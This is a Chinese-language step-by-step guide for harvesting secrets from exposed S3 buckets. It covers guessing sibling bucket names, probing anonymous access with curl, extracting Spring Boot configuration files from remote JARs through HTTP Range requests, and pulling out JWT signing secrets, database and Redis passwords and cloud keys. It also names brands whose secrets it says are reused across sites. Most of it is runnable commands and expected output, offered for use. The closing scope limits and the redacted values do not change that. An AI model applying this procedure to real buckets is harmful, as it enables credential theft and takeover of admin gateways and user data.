# 兄弟 S3 桶匿名可读后端部署 JAR → Range 取 Spring Boot 配置密钥

## 0. 面从哪来

静态资源域名 / CDN 回源 / 前端 JS / 公开日志包里常出现桶名与对象键：

```
https://<static-host>/?list-type=2&max-keys=1000
https://<bucket>.s3.<region>.amazonaws.com/backend/jar/<service>-<ver>.jar
```

看到 `<brand>-prod-public` 这类桶，立刻按运营方命名习惯展开兄弟桶：

```
<brand>-prod-public   <brand>-prod   <brand>-dev   <brand>-test   <brand>-public
```

## 1. 先判 ListBucket，再判 GetObject（两件事，别混）

```bash
# 列桶
curl -sS --noproxy '*' -D - \
  'https://<bucket>.s3.<region>.amazonaws.com/?list-type=2&max-keys=5'
# 200 + application/xml + <ListBucketResult><Name>...</Name><KeyCount>N</KeyCount>
# 403 AccessDenied  => 仅禁 ListBucket，不代表对象不可读，继续下一步
```

```bash
# 对象层（必须带 Range，省流量也避免拉全量痕迹）
curl -sS --noproxy '*' -D - -o /dev/null -H 'Range: bytes=0-0' \
  'https://<bucket>.s3.<region>.amazonaws.com/backend/jar/<service>-<ver>.jar'
# 206 Partial Content
# Content-Range: bytes 0-0/<total>
# Content-Type: application/java-archive      <= 命中
```

阴性对照：猜 5–10 个不存在的键（如 `backend/uaa-1.0.0.jar`），若全部 403，说明是"已知键可读"而非"任意键可读"，结论要写准。

## 2. 不下全量，直接读远端 zip

用知识库 `http-range-精准抽取远端-zip-内任意单文件` 的 `ziprange.py`：

```bash
python3 ziprange.py list \
  'https://<bucket>.s3.<region>.amazonaws.com/backend/jar/<service>-<ver>.jar' \
  '<bucket>.s3.<region>.amazonaws.com' entries.txt
```

脚本内部流程（手搓时照此实现）：

1. `Range: bytes=-65536` 取尾部，定位 EOCD（签名 `PK\x05\x06`）
2. 从 EOCD 读 `cd_offset` / `cd_size`
3. `Range: bytes=<cd_offset>-<cd_offset+cd_size-1>` 取中央目录，解析全部条目
4. 对目标条目读其 local header，再取 compressed data 区段，`zlib.decompress(data, -15)`（raw deflate）

本例实测：97,803,890B 的 JAR，只花约 30KB Range 就拿到 270 条目清单与 1893B 的 `application.yaml`。

优先看：

```
BOOT-INF/classes/application.yaml
BOOT-INF/classes/application.yml
BOOT-INF/classes/application-<profile>.yaml
BOOT-INF/classes/bootstrap.yaml
META-INF/MANIFEST.MF
```

## 3. 配置里抓什么

```yaml
define:
  access-token:
    secret: '<REDACTED>'          # JWT HMAC 签名密钥（管理网关验签用）
  temporary-token:
    secret: '<REDACTED>'          # 临时令牌密钥
auth-jwt-public-key: '<REDACTED>' # RSA 公钥（1024-bit）

spring:
  datasource:
    url: jdbc:mysql://localhost:3306/<db>
    username: <REDACTED>
    password: '<REDACTED>'
  data:
    mongodb:
      uri: mongodb+srv://<user>:<REDACTED>@<cluster>.mongodb.net/<db>
  redis:
    password: '<REDACTED>'
```

要点：
- 多个品牌（noahex / bitradex 这类同源白标）的 JAR 里同名配置**逐字相同** → 密钥跨品牌复用，一份泄露等于多站泄露。
- 密钥长度/字符集记录下来即可，原值入库脱敏。
- 同批制品还会带 MFA 受保护 URL 清单、内部服务域名、OSS/S3 AK 等。

## 4. 字节码确认 secret 的真实用途（别把无关配置当密钥）

```bash
unzip -p <jar> BOOT-INF/classes/<pkg>/filter/gateway/ValidTokenGatewayFilterFactory.class \
  | strings | grep -nE 'HMAC256|token|user-id|USER_ID|Dict'
```

命中形态：

```
Algorithm.HMAC256("${define.access-token.secret}")
com/ex/gateway/common/dict/ClientHeaderRequestDict   -> "token"
com/ex/service/admin/dict/JWTPayloadDict             -> USER_ID / USER_NAME
"sys-user-id"                                        # 验签通过后注入下游的可信头
```

只有看到"读该 secret → 校验 token 头 → 注入 sys-user-id"这条链，才能说这是管理网关的令牌签发/校验密钥；否则只是"某个配置项"。

## 5. 边界与失败点

- ListBucket 403 ≠ 不可读；GetObject 200 才是命中。
- CDN 域可能改写 Range / 缓存 403，用 S3 原生端点复测。
- 前缀不对：试 `deploy/ release/ artifact/ docker/ backend/jar/`。
- Spring Boot 3 的嵌套 `BOOT-INF/lib/*.jar` 里也可能有配置，必要时递归取内层 jar（仍需 Range）。
- 拿不到键名时，先从同桶其它公开对象（日志包、CI 报告、前端 sourcemap）里 grep 出真实键。
- 只读到这一步为止：不连库、不伪造 token、不取用户数据；凭据原值不落库。
